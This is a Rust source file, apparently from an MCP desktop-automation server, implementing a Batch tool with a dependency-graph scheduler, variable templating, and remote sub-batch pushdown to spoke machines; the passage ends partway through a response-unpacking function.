//! Agent-level power tools:
//! - `Batch`: execute multi-step plans server-side in one MCP round-trip with durable checkpointing,
//!   crash-safe `resume: true`, `idempotency_key` deduplication, `parallel: true`, and anti-drift headers.
//! - `SiteMemory`: persistent per-site/per-app quirk memory + `ledger`, `history`, and `selftest` actions.
//! - `SnapshotDiff`: incremental snapshot diffing to cut token payload on repeated polls.
//! All logic here is 100% platform-independent so Windows and macOS share it directly.

use std::collections::{BTreeMap, HashMap, HashSet, VecDeque};
use std::net::TcpStream;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde_json::{json, Value};

use crate::durable::{
    self, AsyncCheckpointWriter, IdempotencyDecision, StepCheckpoint, TaskCheckpoint,
};

fn infer_step_expect_file(step: &Value, tool: &str, args: Option<&Value>) -> Option<String> {
    if let Some(s) = step
        .get("expect_file")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        return Some(s.to_string());
    }
    if tool == "FileSystem" {
        let ag = args.or_else(|| step.get("args"));
        if let Some(ag) = ag {
            let mode = ag.get("mode").and_then(|v| v.as_str()).unwrap_or("");
            if matches!(mode, "write" | "patch" | "write_b64") {
                if let Some(p) = ag
                    .get("path")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    return Some(p.to_string());
                }
            }
        }
    }
    None
}

/// Maximum steps accepted in a single Batch call (raised 40 -> 128 for 100-step bursts without client splitting).
pub(crate) const BATCH_MAX_STEPS: usize = 128;

/// Maximum concurrent steps across a single Batch call (raised 24 -> 32 to saturate dual-Mac fan-out).
pub(crate) const BATCH_MAX_CONCURRENCY: usize = 32;
use crate::AppState;

/// Executes a list of tool calls server-side in one round-trip with optional per-step verification,
/// durable checkpointing (`task_id`, `resume`), `idempotency_key` deduplication, and `parallel` mode.
pub fn run_batch<'a>(st: &'a Arc<AppState>, a: &'a Value) -> std::pin::Pin<Box<dyn std::future::Future<Output = Result<String, String>> + Send + 'a>> {
    Box::pin(async move {
        let bid = crate::action_journal::global_journal().alloc_batch_id();
        let mut out = crate::action_journal::ACTIVE_BATCH_ID
            .scope(Some(bid), run_batch_inner(st, a))
            .await?;
        if !out.contains("[SiteMemory Recall (") {
            let app_hint = extract_focused_app_from_snapshot(&out);
            let url_hint = extract_first_url(&out);
            if app_hint.is_some() || url_hint.is_some() {
                if let Some(recall) = maybe_inject_recall(&st.cfg.dir, app_hint.as_deref(), url_hint.as_deref()) {
                    out.push_str(&recall);
                }
            }
        }
        Ok(out)
    })
}


fn macros_path(cfg_dir: &std::path::Path) -> PathBuf {
    cfg_dir.join("macros.json")
}

fn macros_cache() -> &'static crate::durable::HotJsonCache<BTreeMap<String, Vec<Value>>> {
    static CACHE: std::sync::OnceLock<crate::durable::HotJsonCache<BTreeMap<String, Vec<Value>>>> =
        std::sync::OnceLock::new();
    CACHE.get_or_init(crate::durable::HotJsonCache::new)
}

fn empty_macros_arc() -> Arc<BTreeMap<String, Vec<Value>>> {
    static EMPTY: std::sync::OnceLock<Arc<BTreeMap<String, Vec<Value>>>> = std::sync::OnceLock::new();
    Arc::clone(EMPTY.get_or_init(|| Arc::new(BTreeMap::new())))
}

pub(crate) fn load_macros_arc(cfg_dir: &std::path::Path) -> Arc<BTreeMap<String, Vec<Value>>> {
    macros_cache()
        .get_or_load(&macros_path(cfg_dir), |s| serde_json::from_str(s).ok())
        .unwrap_or_else(empty_macros_arc)
}

fn mutate_macros<R>(
    cfg_dir: &std::path::Path,
    f: impl FnOnce(&mut BTreeMap<String, Vec<Value>>) -> (bool, R),
) -> Result<R, String> {
    let p = macros_path(cfg_dir);
    macros_cache().mutate_and_swap(
        &p,
        |s| serde_json::from_str(s).ok(),
        f,
        |path, map| {
            let s = serde_json::to_string_pretty(map).map_err(|e| e.to_string())?;
            crate::durable::atomic_write(path, &s)
        },
    )
}

fn expand_vars_str(s: &str, vars: &BTreeMap<String, String>) -> String {
    const PREFIX: &str = "{{vars.";
    let Some(first) = s.find(PREFIX) else {
        return s.to_string();
    };
    let mut out = String::with_capacity(s.len());
    let mut cursor = 0;
    let mut pos = first;
    loop {
        out.push_str(&s[cursor..pos]);
        let key_start = pos + PREFIX.len();
        if let Some(rel_end) = s[key_start..].find("}}") {
            let key_end = key_start + rel_end;
            let key = &s[key_start..key_end];
            if let Some(val) = vars.get(key) {
                out.push_str(val);
            } else {
                out.push_str(&s[pos..key_end + 2]);
            }
            cursor = key_end + 2;
        } else {
            out.push_str(&s[pos..]);
            return out;
        }
        match s[cursor..].find(PREFIX) {
            Some(rel_next) => pos = cursor + rel_next,
            None => {
                out.push_str(&s[cursor..]);
                return out;
            }
        }
    }
}

fn expand_vars(val: &Value, vars: &BTreeMap<String, String>) -> Value {
    if vars.is_empty() {
        return val.clone();
    }
    match val {
        Value::String(s) => Value::String(expand_vars_str(s, vars)),
        Value::Array(arr) => Value::Array(arr.iter().map(|v| expand_vars(v, vars)).collect()),
        Value::Object(obj) => {
            let mut m = serde_json::Map::with_capacity(obj.len());
            for (k, v) in obj {
                m.insert(k.clone(), expand_vars(v, vars));
            }
            Value::Object(m)
        }
        other => other.clone(),
    }
}

fn value_contains_needle(val: &Value, needle: &str) -> bool {
    match val {
        Value::String(s) => s.contains(needle),
        Value::Array(arr) => arr.iter().any(|v| value_contains_needle(v, needle)),
        Value::Object(obj) => obj.values().any(|v| value_contains_needle(v, needle)),
        _ => false,
    }
}

fn steps_need_profile(steps: &[Value]) -> bool {
    steps.iter().any(|s| value_contains_needle(s, "{{profile."))
}

#[inline]
fn extract_step_computer(step: &Value) -> &str {
    step.get("computer")
        .or_else(|| step.get("args").and_then(|a| a.get("computer")))
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("local")
}

/// Zero-allocation recursive scanner extracting `{{vars.<name>}}` dependencies directly from JSON Values.
fn collect_var_deps(
    val: &Value,
    produced_by: &HashMap<&str, usize>,
    seen_mask: &mut u128,
    out_deps: &mut Vec<usize>,
) {
    match val {
        Value::String(s) => {
            if s.len()<9 || !s.as_bytes().contains(&b'{') { return; }
            let mut rest = s.as_str();
            while let Some(pos) = rest.find("{{vars.") {
                let after = &rest[pos + 7..];
                let Some(end) = after.find("}}") else {
                    break;
                };
                let var_name = &after[..end];
                if let Some(&prod_idx) = produced_by.get(var_name) {
                    if prod_idx < 128 {
                        let bit = 1u128 << prod_idx;
                        if (*seen_mask & bit) == 0 {
                            *seen_mask |= bit;
                            out_deps.push(prod_idx);
                        }
                    } else if !out_deps.contains(&prod_idx) {
                        out_deps.push(prod_idx);
                    }
                }
                rest = &after[end + 2..];
            }
        }
        Value::Array(arr) => {
            for v in arr {
                collect_var_deps(v, produced_by, seen_mask, out_deps);
            }
        }
        Value::Object(obj) => {
            for v in obj.values() {
                collect_var_deps(v, produced_by, seen_mask, out_deps);
            }
        }
        _ => {}
    }
}

/// Scan the short ordered JSON map once. A series of hashed lookups for
/// absent scheduling fields was more expensive than the planner itself.
#[derive(Default)]
struct StepFields<'a> {
    computer: Option<&'a Value>,
    args: Option<&'a Value>,
    lock: Option<&'a Value>,
    target: Option<&'a Value>,
    dependencies: Option<&'a Value>,
    result: Option<&'a Value>,
}
impl<'a> StepFields<'a> {
    fn read(step:&'a Value) -> Self {
        let mut fields=Self::default();
        if let Value::Object(map)=step {
            for (k,v) in map {
                match k.as_str() {
                    "computer"=>fields.computer=Some(v),
                    "args"=>fields.args=Some(v),
                    "lock"=>fields.lock=Some(v),
                    "target_window"=>fields.target=Some(v),
                    "depends_on"=>fields.dependencies=Some(v),
                    "save_as"=>fields.result=Some(v),
                    _=>{}
                }
            }
        }
        fields
    }
    fn computer(&self)->&'a str {
        self.computer.or_else(||self.args?.get("computer")).and_then(Value::as_str)
            .map(str::trim).filter(|s|!s.is_empty()).unwrap_or("local")
    }
}

/// Strict clients can set parallel, but not the legacy top-level mode.
/// Preserve explicit dependencies and locks in that path too. Invalid edges
/// must fail before a step writes anything, even in a sequential request.
/// Where everything in the caller's last look was, by id.
#[cfg(target_os = "macos")]
fn listed_points(st: &AppState) -> Vec<(i32, i32)> {
    st.worker.labels_snapshot().iter().map(|l| l.pt).collect()
}

#[cfg(not(target_os = "macos"))]
fn listed_points(_: &AppState) -> Vec<(i32, i32)> {
    Vec::new()
}

/// Whether a click with these arguments was aimed at something in that look.
fn listed(points: &[(i32, i32)], args: &Value) -> bool {
    match (args["loc"].as_array().map(Vec::as_slice), args["label"].as_u64()) {
        (Some([x, y]), _) => points.iter().any(|p| x.as_i64() == Some(p.0.into()) && y.as_i64() == Some(p.1.into())),
        (None, Some(id)) => (id as usize) < points.len(),
        _ => false,
    }
}

/// Whether this step and all after it are clicks on things the caller could see,
/// and this one failed only by changing nothing.
fn quiet_press(left: &[Value], err: &str, listed: impl Fn(&Value) -> bool) -> bool {
    left.len() > 1
        && err.contains("[FAILED: no_effect]")
        && left.iter().all(|step| step["tool"] == "Click" && listed(&step["args"]))
}

fn validate_step_order(steps:&[Value],on_error:&str)->Result<bool,String>{
    let mut ordered=false;
    let mut names=HashMap::<&str,Option<usize>>::new();
    for (index,step) in steps.iter().enumerate(){
        let fields=StepFields::read(step);
        if fields.lock.is_some() || fields.target.is_some(){ordered=true}
        if let Some(deps)=fields.dependencies{
            let Some(deps)=deps.as_array() else{return Err(format!("Step {} needs an array of dependencies",index+1))};
            if !deps.is_empty(){
                if on_error=="continue" {return Err("Dependent steps require stopping on a failed prerequisite".into())}
                ordered=true;
            }
            for dep in deps{
                let earlier=dep.as_u64().is_some_and(|i|i<index as u64)
                    || dep.as_str().is_some_and(|name|matches!(names.get(name.trim()),Some(Some(_))));
                if !earlier {return Err(format!("Step {} requires an earlier zero-based index or a unique prior save_as name",index+1))}
            }
        }
        if let Some(name)=fields.result.and_then(Value::as_str).map(str::trim).filter(|s|!s.is_empty()){
            names.entry(name).and_modify(|v|*v=None).or_insert(Some(index));
            ordered=true;
        }
    }
    Ok(ordered)
}

/// Pre-allocated dependency graph and compact per-computer / lock metadata for a Batch (<= 128 steps).
pub(crate) struct BatchDagPlan {
    pub(crate) num_steps: usize,
    pub(crate) num_computers: usize,
    pub(crate) comp_ids: Vec<usize>,
    pub(crate) lock_ids: Vec<Option<usize>>,
    pub(crate) in_degree: Vec<u16>,
    pub(crate) dependents: Vec<Vec<usize>>,
    pub(crate) initial_ready: Vec<usize>,
}

impl BatchDagPlan {
    /// Builds a full DAG plan in a single pass with zero JSON stringification and pre-allocated buffers.
    pub(crate) fn build(steps: &[Value]) -> Self {
        let n = steps.len();
        let mut comp_ids = Vec::with_capacity(n);
        let mut comp_table: Vec<&str> = Vec::with_capacity(4);
        let mut lock_ids = Vec::with_capacity(n);
        let mut lock_table: Vec<(usize, &str)> = Vec::new();
        let mut in_degree = vec![0u16; n];
        let mut dependents: Vec<Vec<usize>> = vec![Vec::new(); n];
        let mut initial_ready = Vec::with_capacity(n);
        let mut produced_by: HashMap<&str, usize> = HashMap::new();
        let mut step_deps_buf: Vec<usize> = Vec::with_capacity(4);

        for (i, stp) in steps.iter().enumerate() {
            let fields=StepFields::read(stp);
            let comp=fields.computer();
            let cid = match comp_table.iter().position(|&c| c == comp) {
                Some(id) => id,
                None => {
                    let id = comp_table.len();
                    comp_table.push(comp);
                    id
                }
            };
            comp_ids.push(cid);

            let lid = fields.lock.or(fields.target)
                .and_then(|v| v.as_str())
                .map(|lk| match lock_table.iter().position(|&(c, l)| c == cid && l == lk) {
                    Some(id) => id,
                    None => {
                        let id = lock_table.len();
                        lock_table.push((cid, lk));
                        id
                    }
                });
            lock_ids.push(lid);

            step_deps_buf.clear();
            let mut seen_mask = 0u128;
            if !produced_by.is_empty() {
                collect_var_deps(stp, &produced_by, &mut seen_mask, &mut step_deps_buf);
            }
            if let Some(deps) = fields.dependencies.and_then(|v| v.as_array()) {
                for dep in deps {
                    let resolved = if let Some(idx_u) = dep.as_u64() {
                        let idx = idx_u as usize;
                        if idx < i { Some(idx) } else { None }
                    } else if let Some(name) = dep.as_str() {
                        produced_by.get(name.trim()).copied().filter(|&idx| idx < i)
                    } else {
                        None
                    };
                    if let Some(prod_idx) = resolved {
                        let bit = 1u128 << (prod_idx & 127);
                        if (seen_mask & bit) == 0 {
                            seen_mask |= bit;
                            step_deps_buf.push(prod_idx);
                        }
                    }
                }
            }
            if step_deps_buf.is_empty() {
                initial_ready.push(i);
            } else {
                in_degree[i] = step_deps_buf.len() as u16;
                for &prod_idx in &step_deps_buf {
                    dependents[prod_idx].push(i);
                }
            }

            if let Some(k) = fields.result
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|x| !x.is_empty())
            {
                produced_by.insert(k, i);
            }
        }

        Self {
            num_steps: n,
            num_computers: comp_table.len().max(1),
            comp_ids,
            lock_ids,
            in_degree,
            dependents,
            initial_ready,
        }
    }

    /// Fast path for `parallel=true` where all steps are independent (skips var dependency scanning).
    pub(crate) fn build_independent(steps: &[Value]) -> Self {
        let n = steps.len();
        let mut comp_ids = Vec::with_capacity(n);
        let mut comp_table: Vec<&str> = Vec::with_capacity(4);
        let mut initial_ready = Vec::with_capacity(n);

        for (i, stp) in steps.iter().enumerate() {
            let comp = extract_step_computer(stp);
            let cid = match comp_table.iter().position(|&c| c == comp) {
                Some(id) => id,
                None => {
                    let id = comp_table.len();
                    comp_table.push(comp);
                    id
                }
            };
            comp_ids.push(cid);
            initial_ready.push(i);
        }

        Self {
            num_steps: n,
            num_computers: comp_table.len().max(1),
            comp_ids,
            lock_ids: vec![None; n],
            in_degree: vec![0; n],
            dependents: vec![Vec::new(); n],
            initial_ready,
        }
    }
}

/// Work-conserving, per-computer-fair event-driven DAG scheduler.
///
/// Always dispatches the ready, lock-free step from the computer with the lowest current in-flight
/// count (breaking ties round-robin), up to `max_concurrency` global in-flight tasks. On dual-Mac
/// fan-out (e.g. Mac mini + MacBook Pro), both nodes saturate evenly at 16 + 16 = 32 concurrent
/// steps without either node starving the other, while single-node bursts still scale to 32.
pub(crate) struct FairDagScheduler {
    plan: BatchDagPlan,
    max_concurrency: usize,
    in_degree: Vec<u16>,
    ready_by_comp: Vec<VecDeque<usize>>,
    in_flight_per_comp: Vec<usize>,
    total_in_flight: usize,
    active_locks_mask: u128,
    pushed_down: Vec<bool>,
    in_flight_steps: Vec<bool>,
    rr_cursor: usize,
    remaining: usize,
}

impl FairDagScheduler {
    pub(crate) fn new(plan: BatchDagPlan, max_concurrency: usize) -> Self {
        let num_comps = plan.num_computers.max(1);
        let mut ready_by_comp = vec![VecDeque::new(); num_comps];
        for &idx in &plan.initial_ready {
            ready_by_comp[plan.comp_ids[idx]].push_back(idx);
        }
        let in_degree = plan.in_degree.clone();
        let remaining = plan.num_steps;
        let pushed_down = vec![false; remaining];
        let in_flight_steps = vec![false; remaining];
        Self {
            plan,
            max_concurrency: max_concurrency.max(1),
            in_degree,
            ready_by_comp,
            in_flight_per_comp: vec![0; num_comps],
            total_in_flight: 0,
            active_locks_mask: 0,
            pushed_down,
            in_flight_steps,
            rr_cursor: 0,
            remaining,
        }
    }

    /// Returns all currently ready, unlocked step indices across all computer queues in ascending order.
    pub(crate) fn ready_unlocked_indices(&self) -> Vec<usize> {
        let mut out = Vec::new();
        for q in &self.ready_by_comp {
            for &idx in q {
                if self.plan.lock_ids[idx].is_none() {
                    out.push(idx);
                }
            }
        }
        out.sort_unstable();
        out
    }

    /// Removes the specified ready step indices from their queues for coalesced remote sub-batch
    /// pushdown without consuming local single-RPC concurrency slots.
    pub(crate) fn pop_for_pushdown(&mut self, indices: &[usize]) {
        for &idx in indices {
            let cid = self.plan.comp_ids[idx];
            if let Some(pos) = self.ready_by_comp[cid].iter().position(|&x| x == idx) {
                self.ready_by_comp[cid].remove(pos);
                self.pushed_down[idx] = true;
            }
        }
    }

    #[inline]
    pub(crate) fn remaining(&self) -> usize {
        self.remaining
    }

    #[inline]
    #[allow(dead_code)]
    pub(crate) fn total_in_flight(&self) -> usize {
        self.total_in_flight
    }

    #[inline]
    #[allow(dead_code)]
    pub(crate) fn comp_id_of(&self, step_idx: usize) -> usize {
        self.plan.comp_ids[step_idx]
    }

    #[inline]
    #[allow(dead_code)]
    pub(crate) fn in_flight_for_comp(&self, comp_id: usize) -> usize {
        self.in_flight_per_comp.get(comp_id).copied().unwrap_or(0)
    }

    /// Pops the next runnable step honoring `max_concurrency`, lock exclusivity, and per-computer fairness.
    pub(crate) fn pop_next_runnable(&mut self) -> Option<usize> {
        if self.total_in_flight >= self.max_concurrency {
            return None;
        }
        let num_comps = self.ready_by_comp.len();
        let mut best: Option<(usize, usize, usize)> = None; // (in_flight, comp_id, queue_pos)

        for offset in 0..num_comps {
            let cid = (self.rr_cursor + offset) % num_comps;
            let q = &self.ready_by_comp[cid];
            if q.is_empty() {
                continue;
            }
            let inflight = self.in_flight_per_comp[cid];
            if let Some((best_inflight, _, _)) = best {
                if inflight >= best_inflight {
                    continue;
                }
            }
            let free_pos = q.iter().position(|&step_idx| match self.plan.lock_ids[step_idx] {
                None => true,
                Some(lid) if lid < 128 => (self.active_locks_mask & (1u128 << lid)) == 0,
                Some(_) => true,
            });
            if let Some(pos) = free_pos {
                best = Some((inflight, cid, pos));
                if inflight == 0 {
                    break;
                }
            }
        }

        let (_, cid, pos) = best?;
        let step_idx = self.ready_by_comp[cid].remove(pos)?;
        if let Some(lid) = self.plan.lock_ids[step_idx] {
            if lid < 128 {
                self.active_locks_mask |= 1u128 << lid;
            }
        }
        self.in_flight_per_comp[cid] += 1;
        self.total_in_flight += 1;
        if let Some(slot) = self.in_flight_steps.get_mut(step_idx) {
            *slot = true;
        }
        self.rr_cursor = (cid + 1) % num_comps;
        Some(step_idx)
    }

    /// `[W18-02]` Returns 1-based indices of all currently in-flight steps (including pushed-down remote batches).
    pub(crate) fn in_flight_step_numbers(&self) -> Vec<usize> {
        self.in_flight_steps
            .iter()
            .enumerate()
            .filter_map(|(i, &active)| {
                if active || self.pushed_down.get(i).copied().unwrap_or(false) {
                    Some(i + 1)
                } else {
                    None
                }
            })
            .collect()
    }

    /// Marks an in-flight step completed, releases its lock, and unlocks any ready dependents in O(deg).
    pub(crate) fn mark_completed(&mut self, step_idx: usize) {
        if let Some(slot) = self.in_flight_steps.get_mut(step_idx) {
            *slot = false;
        }
        if self.pushed_down[step_idx] {
            self.pushed_down[step_idx] = false;
        } else {
            let cid = self.plan.comp_ids[step_idx];
            self.in_flight_per_comp[cid] = self.in_flight_per_comp[cid].saturating_sub(1);
            self.total_in_flight = self.total_in_flight.saturating_sub(1);
        }
        self.remaining = self.remaining.saturating_sub(1);
        if let Some(lid) = self.plan.lock_ids[step_idx] {
            if lid < 128 {
                self.active_locks_mask &= !(1u128 << lid);
            }
        }
        for &dep_idx in &self.plan.dependents[step_idx] {
            let deg = &mut self.in_degree[dep_idx];
            *deg = deg.saturating_sub(1);
            if *deg == 0 {
                let dep_cid = self.plan.comp_ids[dep_idx];
                self.ready_by_comp[dep_cid].push_back(dep_idx);
            }
        }
    }

}

fn prepare_step_args(raw_args: Value, profile_map: &BTreeMap<String, String>, vars: &BTreeMap<String, String>) -> Value {
    if profile_map.is_empty() && vars.is_empty() {
        return raw_args;
    }
    let after_profile = if profile_map.is_empty() {
        raw_args
    } else {
        crate::vault::expand_templates(&raw_args, profile_map)
    };
    if vars.is_empty() {
        after_profile
    } else {
        expand_vars(&after_profile, vars)
    }
}

fn default_retry_delay_ms(tool: &str) -> u64 {
    match tool {
        "FileSystem" | "PowerShell" | "SiteMemory" | "Process" | "Registry" | "Clipboard" | "DisplayInventory" | "Computers" | "Scrape" => 35,
        _ => 100,
    }
}

fn format_timing_telemetry(step_times: &[u64], wall_ms: u128, is_concurrent: bool) -> String {
    if step_times.is_empty() {
        return String::new();
    }
    let sum_ms: u64 = step_times.iter().copied().sum();
    let max_ms: u64 = step_times.iter().copied().max().unwrap_or(0);
    if is_concurrent && wall_ms > 0 && sum_ms as u128 > wall_ms {
        let speedup = (sum_ms as f64) / (wall_ms as f64);
        format!(" | sum={sum_ms}ms max={max_ms}ms speedup={speedup:.1}x")
    } else {
        format!(" | sum={sum_ms}ms max={max_ms}ms")
    }
}

fn clean_var_value(raw: &str) -> String {
    let mut s = raw.trim();
    // Strip standard PowerShell header `[shell=... | exit=0 | ...ms]` if present on first line
    if let Some(rest) = s.strip_prefix("[shell=") {
        if let Some(nl) = rest.find('\n') {
            s = rest[nl + 1..].trim();
        } else if let Some(pipe) = rest.find("] | ") {
            s = rest[pipe + 4..].trim();
        }
    }
    // Strip trailing auto-heal / retry annotations so piped vars stay pure
    let mut out = s.to_string();
    loop {
        let trimmed = out.trim_end();
        if let Some(stripped) = trimmed.strip_suffix("[auto-healed]") {
            out = stripped.trim_end().to_string();
            continue;
        }
        if let Some(idx) = trimmed.rfind(" [recovered after ") {
            if trimmed.ends_with(" retries]") {
                out = trimmed[..idx].trim_end().to_string();
                continue;
            }
        }
        break;
    }
    out
}


fn default_one_u32() -> u32 {
    1
}

/// Wire representation of a single step result returned by a remote spoke executing a pushed-down sub-batch.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub(crate) struct SubBatchStepResult {
    pub(crate) index: usize,
    pub(crate) ok: bool,
    pub(crate) ms: u64,
    #[serde(default = "default_one_u32")]
    pub(crate) attempts: u32,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub(crate) err: Option<String>,
    pub(crate) preview: String,
    #[serde(default)]
    pub(crate) raw: String,
}

/// Structured response envelope for pushed-down remote sub-batches (`__subbatch_json: true`).
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub(crate) struct SubBatchPayload {
    pub(crate) __wmcp_subbatch: u8,
    pub(crate) steps: Vec<SubBatchStepResult>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum SubBatchUnpackError {
    /// Transport/offline/auth failure: fail the group cleanly without multiplying network retries.
    HardError(String),
    /// Protocol or format mismatch (e.g. older spoke): fall back safely to per-step dispatch.
    Fallback(String),
}

#[derive(Debug, Clone)]
pub(crate) struct PushdownCandidate {
    pub(crate) orig_idx: usize,
    pub(crate) node_name: String,
    pub(crate) substep: Value,
}

#[derive(Debug, Clone)]
pub(crate) struct RemoteSubBatchGroup {
    pub(crate) node_name: String,
    pub(crate) orig_indices: Vec<usize>,
    pub(crate) substeps: Vec<Value>,
}

struct SubBatchStepMeta {
    orig_idx: usize,
    tool: String,
    save_as: Option<String>,
    idem_key: Option<String>,
    step_args: Value,
    step_raw: Value,
}

struct BatchStepOutcome {
    idx: usize,
    wtag: usize,
    tool: String,
    save_as: Option<String>,
    idem_key: Option<String>,
    ms: u64,
    attempts: u32,
    step_err: Option<String>,
    preview: String,
    raw_text: String,
}

#[inline]
fn step_target_computer(step: &Value) -> Option<&str> {
    step.get("computer")
        .or_else(|| step.get("args").and_then(|a| a.get("computer")))
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

/// Returns true if a remote step can be safely coalesced into a remote spoke `Batch` call.
/// Returns false for hub-only tools, local auto-heal/repair hooks, branching hooks, or unresolved
/// local `{{vars.*}}` / `{{profile.*}}` placeholders so those steps fall back gracefully on the hub.
pub(crate) fn is_step_pushdown_eligible(
    step: &Value,
    tool: &str,
    prepared_args: &Value,
    batch_auto_heal: bool,
) -> bool {
    if tool.is_empty() || matches!(tool, "Batch" | "Computers" | "ReportProblem") {
        return false;
    }
    let step_auto_heal = step
        .get("auto_heal")
        .and_then(|v| v.as_bool())
        .unwrap_or(batch_auto_heal);
    if step_auto_heal {
        return false;
    }
    if step.get("on_fail_cmd").is_some()
        || step.get("on_fail_step").is_some()
        || step.get("wait_on_gate").and_then(|v| v.as_bool()).unwrap_or(false)
        || step.get("if_contains").is_some()
        || step.get("if_not_contains").is_some()
        || step.get("until_contains").is_some()
        || step.get("branch").is_some()
    {
        return false;
    }
    if value_contains_needle(prepared_args, "{{vars.")
        || value_contains_needle(prepared_args, "{{profile.")
    {
        return false;
    }
    for check_key in ["verify_contains", "verify_not_contains"] {
        if let Some(v) = step.get(check_key) {
            if value_contains_needle(v, "{{vars.") || value_contains_needle(v, "{{profile.") {
                return false;
            }
        }
    }
    true
}

/// Builds a spoke-local step object with `computer` stripped and hub-expanded `args`.
pub(crate) fn build_remote_substep(step: &Value, tool: &str, mut prepared_args: Value) -> Value {
    if let Some(obj) = prepared_args.as_object_mut() {
        obj.remove("computer");
    }
    let mut m = serde_json::Map::with_capacity(6);
    m.insert("tool".into(), Value::String(tool.to_string()));
    m.insert("args".into(), prepared_args);
    for key in [
        "verify_contains",
        "verify_not_contains",
        "allow_nonzero_exit",
        "retries",
        "retry_delay_ms",
        "step_timeout_ms",
    ] {
        if let Some(v) = step.get(key) {
            m.insert(key.into(), v.clone());
        }
    }
    Value::Object(m)
}

/// Constructs the forwarded `Batch` argument payload for a coalesced remote sub-batch.
pub(crate) fn build_remote_subbatch_args(substeps: Vec<Value>, max_chars: usize) -> Value {
    json!({
        "steps": substeps,
        "mode": "parallel",
        "parallel": true,
        "on_error": "continue",
        "max_chars_per_step": max_chars,
        "__subbatch_json": true
    })
}

/// Groups eligible remote steps by canonical spoke name.
/// Spokes with `>= 2` eligible steps are coalesced into one or more chunks (each `<= chunk_limit_fn(name)`);
/// spokes with only 1 eligible step (or a trailing 1-step remainder) are returned in `singles`.
pub(crate) fn coalesce_remote_candidates<F>(
    candidates: Vec<PushdownCandidate>,
    chunk_limit_fn: F,
) -> (Vec<RemoteSubBatchGroup>, Vec<usize>)
where
    F: Fn(&str) -> usize,
{
    let mut order: Vec<String> = Vec::new();
    let mut by_node: HashMap<String, Vec<(usize, Value)>> = HashMap::new();
    for c in candidates {
        if !by_node.contains_key(&c.node_name) {
            order.push(c.node_name.clone());
        }
        by_node
            .entry(c.node_name)
            .or_default()
            .push((c.orig_idx, c.substep));
    }

    let mut groups = Vec::new();
    let mut singles = Vec::new();
    for node_name in order {
        let Some(items) = by_node.remove(&node_name) else {
            continue;
        };
        if items.len() < 2 {
            for (orig_idx, _) in items {
                singles.push(orig_idx);
            }
            continue;
        }
        let limit = chunk_limit_fn(&node_name).clamp(2, BATCH_MAX_STEPS);
        let mut iter = items.into_iter();
        loop {
            let chunk: Vec<(usize, Value)> = iter.by_ref().take(limit).collect();
            if chunk.is_empty() {
                break;
            }
            if chunk.len() < 2 {
                for (orig_idx, _) in chunk {
                    singles.push(orig_idx);
                }
            } else {
                let mut orig_indices = Vec::with_capacity(chunk.len());
                let mut substeps = Vec::with_capacity(chunk.len());
                for (oi, stp) in chunk {
                    orig_indices.push(oi);
                    substeps.push(stp);
                }
                groups.push(RemoteSubBatchGroup {
                    node_name: node_name.clone(),
                    orig_indices,
                    substeps,
                });
            }
        }
    }
    (groups, singles)
}

fn format_remote_preview(preview: &str, node_name: &str, max_chars: usize) -> String {
    let trimmed = preview.trim_start();
    let tag = format!("[{node_name}] ");
    if trimmed.is_empty() || trimmed.starts_with(&tag) {
        return crate::util::truncate_chars(preview, max_chars);
    }
    let is_json = (trimmed.starts_with('{') || trimmed.starts_with('['))
        && serde_json::from_str::<Value>(trimmed).is_ok();
    if is_json {
        crate::util::truncate_chars(preview, max_chars)
    } else {
        crate::util::truncate_chars(&format!("{tag}{preview}"), max_chars)
    }
}

/// Parses a legacy text-formatted `Batch` response from a pre-v0.24 spoke that ignored `__subbatch_json`.
fn parse_legacy_subbatch_text(
    text: &str,
    expected_len: usize,
    node_name: &str,
    max_chars: usize,
) -> Option<Vec<SubBatchStepResult>> {
    let mut slots: Vec<Option<SubBatchStepResult>> = vec![None; expected_len];
    let mut found = 0usize;
    for line in text.lines() {
        let Some(rest) = line.strip_prefix('[') else {
            continue;
        };
        let close = match rest.find(']') {
            Some(c) => c,
            None => continue,
        };
        let idx_part = &rest[..close];
        let step_num_str = idx_part.split_whitespace().next().unwrap_or("");
        let Ok(step_num) = step_num_str.parse::<usize>() else {
            continue;
        };
        if step_num == 0 || step_num > expected_len {
            continue;
        }
        let idx = step_num - 1;
        if slots[idx].is_some() {
            continue;
        }
        let after = rest[close + 1..].trim_start();
        let (ok, tail) = if let Some(t) = after.strip_prefix("OK") {
            (true, t.trim_start())
        } else if let Some(t) = after.strip_prefix("FAIL") {
            (false, t.trim_start())
        } else {
            continue;
        };
        let Some(colon) = tail.find("): ") else {
            continue;
        };
        let header_part = &tail[..colon];
        let ms = header_part
            .rfind('(')
            .and_then(|p| header_part[p + 1..].strip_suffix("ms"))
            .and_then(|s| s.parse::<u64>().ok())
            .unwrap_or(0);
        let body = &tail[colon + 3..];
        let preview = format_remote_preview(body, node_name, max_chars);
        slots[idx] = Some(SubBatchStepResult {
            index: idx,
            ok,
            ms,
            attempts: 1,
            err: if ok { None } else { Some(body.to_string()) },
            preview,
            raw: body.to_string(),
        });
        found += 1;
    }
    if found == expected_len {
        Some(slots.into_iter().map(|s| s.unwrap()).collect())
    } else {
        None
    }
}

/// Unpacks a remote `Batch` response into exact step-index order (`0..expected_len`).
pub(crate) fn unpack_subbatch_response(
    resp: &Value,
    expected_len: usize,
    node_name: &str,
    max_chars: usize,
) -> Result<Vec<SubBatchStepResult>, SubBatchUnpackError> {
    let is_err = resp.get("isError").and_then(|v| v.as_bool()).unwrap_or(false);
    let text = resp
        .get("content")
        .and_then(|c| c.as_array())
        .and_then(|a| a.first())
        .and_then(|b| b.get("text"))
        .and_then(|t| t.as_str())
        .unwrap_or("");
    if is_err {
        let lower = text.to_ascii_lowercase();
        if lower.contains("offline")
            || lower.contains("rejected the hub's api key")
            || lower.contains("did not finish batch within")
            || lower.contains("unreachable")
        {
            return Err(SubBatchUnpackError::HardError(text.to_string()));
        }
